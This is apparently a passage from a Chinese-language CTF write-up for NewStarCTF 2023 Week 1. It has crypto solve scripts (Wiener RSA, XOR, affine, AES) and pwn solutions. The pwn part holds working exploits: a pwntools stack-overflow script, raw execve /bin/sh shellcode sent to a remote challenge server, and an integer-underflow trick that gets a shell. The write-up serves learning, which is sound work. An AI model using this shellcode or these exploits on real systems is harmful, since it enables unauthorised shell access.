    if ( h != 2 and h != 3 and h != 5 and h != 6 and h != 7 and h != 8 ):
        # take square root if you must
        t = isqrt(n)
        if t*t == n:
            return t
        else:
            return -1

    return -1

def wiener_hack(e, n):
    frac = rational_to_contfrac(e, n)
    convergents = convergents_from_contfrac(frac)
    for (k, d) in convergents:
        if k != 0 and (e * d - 1) % k == 0:
            phi = (e * d - 1) // k
            s = n - phi + 1
            discr = s * s - 4 * n
            if (discr >= 0):
                t = is_perfect_square(discr)
                if t != -1 and (s + t) % 2 == 0:
                    print("Hacked!")
                    return d
    return False
def main():
    n = 19873634983456087520110552277450497529248494581902299327237268030756398057752510103012336452522030173329321726779935832106030157682672262548076895370443461558851584951681093787821035488952691034250115440441807557595256984719995983158595843451037546929918777883675020571945533922321514120075488490479009468943286990002735169371404973284096869826357659027627815888558391520276866122370551115223282637855894202170474955274129276356625364663165723431215981184996513023372433862053624792195361271141451880123090158644095287045862204954829998614717677163841391272754122687961264723993880239407106030370047794145123292991433
    e = 8614531087131806536072176126608505396485998912193090420094510792595101158240453985055053653848556325011409922394711124558383619830290017950912353027270400567568622816245822324422993074690183971093882640779808546479195604743230137113293752897968332220989640710311998150108315298333817030634179487075421403617790823560886688860928133117536724977888683732478708628314857313700596522339509581915323452695136877802816003353853220986492007970183551041303875958750496892867954477510966708935358534322867404860267180294538231734184176727805289746004999969923736528783436876728104351783351879340959568183101515294393048651825
    c = 6755916696778185952300108824880341673727005249517850628424982499865744864158808968764135637141068930913626093598728925195859592078242679206690525678584698906782028671968557701271591419982370839581872779561897896707128815668722609285484978303216863236997021197576337940204757331749701872808443246927772977500576853559531421931943600185923610329322219591977644573509755483679059951426686170296018798771243136530651597181988040668586240449099412301454312937065604961224359235038190145852108473520413909014198600434679037524165523422401364208450631557380207996597981309168360160658308982745545442756884931141501387954248
    d = wiener_hack(e, n)
    m = pow(c,d,n)
    print (long_to_bytes(m))
if __name__=="__main__":
    main()
```

拿到flag：`flag{learn_some_continued_fraction_technique#dc16885c}`

### babyxor

打开附件，得到一段python：

```python
from secret import *

ciphertext = []

for f in flag:
    ciphertext.append(f ^ key)

print(bytes(ciphertext).hex())
# e9e3eee8f4f7bffdd0bebad0fcf6e2e2bcfbfdf6d0eee1ebd0eabbf5f6aeaeaeaeaeaef2
```

由于已知flag是`flag{`开头的，所以我们可以得到key的值，编写解密脚本：

```python
ciphertext_hex = 'e9e3eee8f4f7bffdd0bebad0fcf6e2e2bcfbfdf6d0eee1ebd0eabbf5f6aeaeaeaeaeaef2'

# 将16进制字符串转换为字节列表
ciphertext_bytes = bytes.fromhex(ciphertext_hex)

# 解密密文
plaintext = []
for c in ciphertext_bytes:
    print(chr(ord(chr(c))^143),end='')
    #plaintext.append(c ^ key)

# 将字节列表转换为字符串
plaintext_str = ''.join([chr(p) for p in plaintext])

print(plaintext_str)
```

得到flag：`flag{x0r_15_symm3try_and_e4zy!!!!!!}`

### babyencoding

使用cyberchef，第一段得到`flag{dazzling_encoding#4e0ad4`，第二段得到：`f0ca08d1e1d0f10c0c7afe422fea7`，第三段使用UUencode解密[UUencode加密/解密 - Bugku CTF](https://ctf.bugku.com/tool/uuencode)，得到`c55192c992036ef623372601ff3a}`。

拼接一下，得到flag：`flag{dazzling_encoding#4e0ad4f0ca08d1e1d0f10c0c7afe422fea7c55192c992036ef623372601ff3a}`

### Affine

附件一段python

```python
from flag import flag, key

ciphertext = []

for f in flag:
    ciphertext.append((key[0]*f + key[1]) % 256)

print(bytes(ciphertext).hex())

# dd4388ee428bdddd5865cc66aa5887ffcca966109c66edcca920667a88312064
```

因为flag前4个字母是flag，因此可以列出4个方程

```apache
221+256*a=key0*102+key1
67+256*b=key0*108+key1
136+256*c=key0*97+key1
238+256*d=key0*103+key1
```

得到

```apache
key0 = (52 + 256 * (a - b + c - d)) / -12
key1 = 221 + 256 * a - key0 * 102
```

测试猜测key0=17，key1=23

解密

```python
# 密文和密钥
ciphertext_hex = "dd4388ee428bdddd5865cc66aa5887ffcca966109c66edcca920667a88312064"
key = (17, 23)  # 请将a和b替换为实际的密钥值

# 计算key[0]的模数逆
def mod_inverse(a, m):
    m0, x0, x1 = m, 0, 1
    while a > 1:
        q = a // m
        m, a = a % m, m
        x0, x1 = x1 - q * x0, x0
    return x1 + m0 if x1 < 0 else x1

# 将密文转换为字节列表
ciphertext_bytes = bytes.fromhex(ciphertext_hex)
flag = []

# 逆向解密
for c in ciphertext_bytes:
    original_byte = ((c - key[1]) * mod_inverse(key[0], 256)) % 256
    flag.append(original_byte)

# 将解密后的字节列表转换为字符串
original_flag = bytes(flag).decode('utf-8')

print(original_flag)
```

得到flag：`flag{4ff1ne_c1pher_i5_very_3azy}`

### babyaes

打开附件

```python
from Crypto.Cipher import AES
import os
from flag import flag
from Crypto.Util.number import *

def pad(data):
    return data + b"".join([b'\x00' for _ in range(0, 16 - len(data))])

def main():
    flag_ = pad(flag)
    key = os.urandom(16) * 2
    iv = os.urandom(16)
    print(bytes_to_long(key) ^ bytes_to_long(iv) ^ 1)
    aes = AES.new(key, AES.MODE_CBC, iv)
    enc_flag = aes.encrypt(flag_)
    print(enc_flag)

if __name__ == "__main__":
    main()
# 3657491768215750635844958060963805125333761387746954618540958489914964573229
# b'>]\xc1\xe5\x82/\x02\x7ft\xf1B\x8d\n\xc1\x95i'
```

key是**32bytes**,**256bits** ；iv是**16bytes ,128bits**

key^iv ，那么只有 iv 与 key的**低128位**相异或，所以**key的高128位是固定不变的**。所以输出结果的高128bits,就是key的高128bits,进而可以得到key的所有值256bits。

之后key的低128bits，与输出结果的低128bits相异或，所得结果就是iv的值了

解密：

```python
from Crypto.Cipher import AES
import os
from gmpy2 import*
from Crypto.Util.number import*

xor = 3657491768215750635844958060963805125333761387746954618540958489914964573229^1
enc_flag = b'>]\xc1\xe5\x82/\x02\x7ft\xf1B\x8d\n\xc1\x95i'
out = long_to_bytes(xor)
key = out[:16]*2
# print(key)
iv = bytes_to_long(key[16:])^bytes_to_long(out[16:])
# print(iv)
iv = long_to_bytes(iv)
# print(iv)
aes = AES.new(key,AES.MODE_CBC,iv)
flag = aes.decrypt(enc_flag)
print(flag)
```

得到`b'firsT_cry_Aes\x00\x00\x00'`

flag：`flag{firsT_cry_Aes}`

## Pwn

3/5

### ret2text

栈溢出

ida打开发现明显的栈溢出，而且还有后门backdoor()函数

反汇编代码

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char buf[32]; // [rsp+0h] [rbp-20h] BYREF

  init(argc, argv, envp);
  puts("Welcome to NewStar CTF!!");
  puts("Show me your magic");
  read(0, buf, 0x100uLL);
  return 0;
}
```

backdoor代码

```c
int backdoor()
{
  puts("Congratulations!!!");
  return execve("/bin/sh", 0LL, 0LL);
}
```

backdoor地址00000000004011FB

编写脚本

```python
from pwn import *

return_address = 0x4011FB
padding = b'A' * 40

# 构造payload
payload = padding + p64(return_address)

# 连接目标服务
r = remote('node4.buuoj.cn',27081)
r.recvline()
r.recvline()
# 发送payload
r.sendline(payload)

# 接收响应
r.interactive()
```

之后直接cat flag即可拿到flag：`flag{11b564d9-fb42-41c6-a215-a750c4fc8c28}`

### ezshellcode

反汇编

```c
int __cdecl __noreturn main(int argc, const char **argv, const char **envp)
{
  void *buf; // [rsp+8h] [rbp-8h]

  init(argc, argv, envp);
  buf = (void *)(int)mmap((void *)0x66660000, 0x1000uLL, 7, 50, -1, 0LL);
  puts("Welcome to NewStar CTF!!");
  puts("Show me your magic");
  read(0, buf, 0x100uLL);
  JUMPOUT(0x66660000LL);
}
```

直接写shellcode即可，网上随便搜一个shellcode，编写脚本

```python
from pwn import *

# shellcode
shellcode = b'\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\xb0\x3b\x99\x0f\x05'

# 启动进程
r = remote('node4.buuoj.cn',28681)

# 读取欢迎信息
print(r.recv())

# 写入shellcode到内存块
r.sendline(shellcode)

r.interactive()

# 关闭进程
r.close()
```

直接cat flag

### newstar shop

主函数

```c
int __cdecl __noreturn main(int argc, const char **argv, const char **envp)
{
  int v3; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v4; // [rsp+8h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  init(argc, argv, envp);
  while ( 1 )
  {
    menu();
    if ( (int)__isoc99_scanf("%d", &v3) <= 0 )
      puts("Invalid input");
    switch ( v3 )
    {
      case 1:
        shop();
        break;
      case 2:
        makemoney();
        break;
      case 3:
        dont_try();
        break;
      default:
        puts("nothing here");
        puts("\n");
        break;
    }
  }
}
```

menu()

```c
unsigned __int64 menu()
{
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  puts("=================");
  puts("1.Go to the shop ");
  puts("2.Make some money");
  puts("3.Don't choose   ");
  puts("=================");
  puts("\n");
  return v1 - __readfsqword(0x28u);
}
```

shop()

```c
unsigned __int64 shop()
{
  int v1; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  puts("=============================");
  puts("===Welcome to newstar shop===");
  puts("=============================");
  puts("1.newstar's gift          20$");
  puts("2.pwn write up            40$");
  puts("3.shell                 9999$");
  puts("\n");
  puts("All things are only available for one day!");
  puts("What do you want to buy?");
  puts("\n");
  if ( (int)__isoc99_scanf("%d", &v1) <= 0 )
    puts("Invalid input");
  if ( v1 != 3 )
  {
    if ( v1 > 3 )
    {
LABEL_17:
      puts("nothing here");
      puts("\n");
      return v2 - __readfsqword(0x28u);
    }
    if ( v1 == 1 )
    {
      if ( (unsigned int)money > 0x13 )
      {
        money -= 20;
        puts("You buy a newstar's gift");
        puts("That is the gift:");
        puts("What will happen when int transfer to unsigned int?");
        goto LABEL_10;
      }
    }
    else
    {
      if ( v1 != 2 )
        goto LABEL_17;
      if ( (unsigned int)money > 0x27 )
      {
        money -= 40;
        puts("You buy a pwn write up");
        puts("That is free after the match,haha");
        goto LABEL_10;
      }
    }
    puts("Sorry,you don't have enough money");
LABEL_10:
    puts("\n");
    return v2 - __readfsqword(0x28u);
  }
  if ( (unsigned int)money > 0x270E )
  {
    money = 0;
    puts("How do you buy it?");
    puts("\n");
    system("/bin/sh");
  }
  else
  {
    puts("Sorry,you don't have enough money");
    puts("\n");
  }
  return v2 - __readfsqword(0x28u);
}
```

makemoney()

```c
unsigned __int64 makemoney()
{
  int v1; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  puts("============================");
  puts("==========Job list==========");
  puts("============================");
  puts("1.McDonald part time job 20$");
  puts("2.MeiTuan takeout        40$");
  puts("3.Giving out leaflets    60$");
  puts("What do you want to do?");
  puts("\n");
  if ( (int)__isoc99_scanf("%d", &v1) <= 0 )
    puts("Invalid input");
  switch ( v1 )
  {
    case 1:
      if ( hour <= 3 )
        goto LABEL_12;
      puts("You chose McDonald's part time job");
      puts("It took you 4hours and earned 20$");
      puts("\n");
      hour -= 4;
      money += 20;
      break;
    case 2:
      if ( hour <= 7 )
      {
LABEL_12:
        puts("You need to rest");
        puts("\n");
        return v2 - __readfsqword(0x28u);
      }
      puts("You chose MeiTuan takeout");
      puts("It took you 8hours and earned 40$");
      puts("\n");
      hour -= 8;
      money += 40;
      break;
    case 3:
      if ( hour > 11 )
      {
        puts("You chose giving out leaflets");
        puts("It took you 12hours and earned 60$");
        puts("\n");
        hour -= 12;
        money += 60;
        return v2 - __readfsqword(0x28u);
      }
      goto LABEL_12;
    default:
      puts("nothing here");
      puts("\n");
      return v2 - __readfsqword(0x28u);
  }
  return v2 - __readfsqword(0x28u);
}
```

dont_try()

```c
unsigned __int64 dont_try()
{
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  if ( chance )
  {
    puts("You shouldn't choose this");
    puts("Please remember, the shop owner doesn't like his secret to be found");
    puts("To punish your choice, you will lose 50$ and you will never be able to choose it!");
    puts("\n");
    money -= 50;
    --chance;
  }
  return v1 - __readfsqword(0x28u);
}
```

原理：有符号型负数int转化为无符号int会导致无符号int数值特别大

因此，先把所有money花光，之后去dont_try()函数减钱，将其变成负数，即可买到shell

## 总结

作为新生赛，还是比较简单的，对初学者比较友好。

贴一个官方wp：[NewStarCTF 2023 Week1 官方WriteUp (shimo.im)](https://shimo.im/docs/XKq421EBKzFyRzAN/read)
